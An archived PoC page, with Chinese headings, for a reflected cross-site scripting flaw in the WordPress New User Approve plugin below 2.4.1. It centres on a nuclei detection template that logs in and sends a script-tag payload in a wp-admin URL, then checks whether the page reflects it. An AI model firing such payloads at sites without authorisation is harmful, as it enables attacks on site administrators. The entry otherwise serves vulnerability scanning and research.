---
title: 'new-user-approve-xss: WordPress New User Approve <2.4.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress New User Approve
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/new-user-approve-xss.yaml
biupoc_url: https://poc.biu.life/ti/aibL-P6TJmNG2jF5GJNcRkLXpYIoPeUK0NNvA_P9NSGdmJorjdv9U1EFKzqd-LRjnQa2MNtuvE4ZCJSPJW6lazRyjYn7rMKI-vHPtmCXPulhRc5MCXXhZNLiJg7TVAap
references:
- https://wpscan.com/plugin/new-user-approve/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/new-user-approve
- https://s4e.io/tools/wordpress-new-user-approve-cross-site-scripting
- https://a8cteam5105.wordpress.com/vulnerability/17f99601-f5c9-4300-9b4a-6d75fa7ab94a/
- https://es.wordpress.org/plugins/new-user-approve/
- https://newuserapprove.com/
---

# new-user-approve-xss: WordPress New User Approve <2.4.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aibL-P6TJmNG2jF5GJNcRkLXpYIoPeUK0NNvA_P9NSGdmJorjdv9U1EFKzqd-LRjnQa2MNtuvE4ZCJSPJW6lazRyjYn7rMKI-vHPtmCXPulhRc5MCXXhZNLiJg7TVAap) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress New User Approve
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress New User Approve 2.4.1 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: new-user-approve-xss

info:
  name: WordPress New User Approve <2.4.1 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress New User Approve 2.4.1 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/17f99601-f5c9-4300-9b4a-6d75fa7ab94a
    - https://wordpress.org/plugins/new-user-approve
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: wordpress,xss,authenticated,wp-plugin,wpscan,wp,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/index.php?a%22%3E%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '?a"><script>alert(1)</script>&new-user-approve-settings'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022024c864a7be18d4586411472334b173b0f874426b54a61cec210faff2b2e2cf51022100f1163ca22f42905abfeee652d0888eccab8eae7cf4f261def4e761c92aea3ecd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_new-user-approve-xss-wordpress-new-user-approve-2-4-1-cross-site-scripting.yaml`](../../pocs/2025/2025_new-user-approve-xss-wordpress-new-user-approve-2-4-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/new-user-approve-xss.yaml
- https://wpscan.com/plugin/new-user-approve/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/new-user-approve
- https://s4e.io/tools/wordpress-new-user-approve-cross-site-scripting
- https://a8cteam5105.wordpress.com/vulnerability/17f99601-f5c9-4300-9b4a-6d75fa7ab94a/
- https://es.wordpress.org/plugins/new-user-approve/
- https://newuserapprove.com/
